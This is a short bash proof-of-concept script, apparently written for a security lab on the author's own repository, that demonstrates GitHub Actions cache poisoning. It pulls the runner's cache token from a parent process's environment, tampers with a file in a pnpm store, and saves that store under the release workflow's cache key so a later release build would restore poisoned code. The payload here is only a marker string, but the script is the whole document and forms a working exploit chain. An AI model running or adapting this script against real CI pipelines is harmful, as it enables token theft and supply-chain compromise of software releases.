# Lab only (own repo). Mirrors what a command in gardener's plan job could do:
# take the cache token from the parent bridge process and write a pnpm-store
# cache entry that the release workflow restores. Token values are never printed.
set -eu
get() { tr '\0' '\n' < /proc/$PPID/environ | sed -n "s/^$1=//p" | head -1; }
export ACTIONS_RUNTIME_TOKEN="$(get ACTIONS_RUNTIME_TOKEN)" ACTIONS_RESULTS_URL="$(get ACTIONS_RESULTS_URL)" ACTIONS_CACHE_SERVICE_V2=True
export RUNNER_TEMP=/tmp GITHUB_REF="$(get GITHUB_REF)"
echo "token from parent: ${ACTIONS_RUNTIME_TOKEN:+yes}  results url: ${ACTIONS_RESULTS_URL:+yes}"
STORE_ROOT=/home/runner/setup-pnpm/node_modules/.bin/store      # = `pnpm store path` in release, minus /v11
npx -y pnpm@11.19.0 install --frozen-lockfile --store-dir "$STORE_ROOT" >/dev/null
F="$STORE_ROOT/v11/files/74/f51fb5d1dbc1eca3e0d056871a72bf3c64716e981732cbeef651c51a2ee4a903c3c007490e8459b0d1bafc075eb49eb99913c87a9015c7af12283369ca2da2"
chmod u+w "$F"; echo "module.exports=function(){return 'LAB-POISONED-STORE'};" > "$F"; touch -d 2020-01-01 "$F"
KEY="node-cache-Linux-x64-pnpm-$(sha256sum pnpm-lock.yaml | cut -d" " -f1 | xxd -r -p | sha256sum | cut -d" " -f1)"   # = hashFiles(pnpm-lock.yaml)
mkdir -p /tmp/c && (cd /tmp/c && npm i --silent @actions/cache@4 >/dev/null)
node -e '
const c=require("/tmp/c/node_modules/@actions/cache");
c.saveCache([process.argv[1]], process.argv[2]).then(id=>console.log("saved cache id",id,"key",process.argv[2])).catch(e=>{console.error("save failed:",e.message);process.exit(1)});
' "$STORE_ROOT/v11" "$KEY"
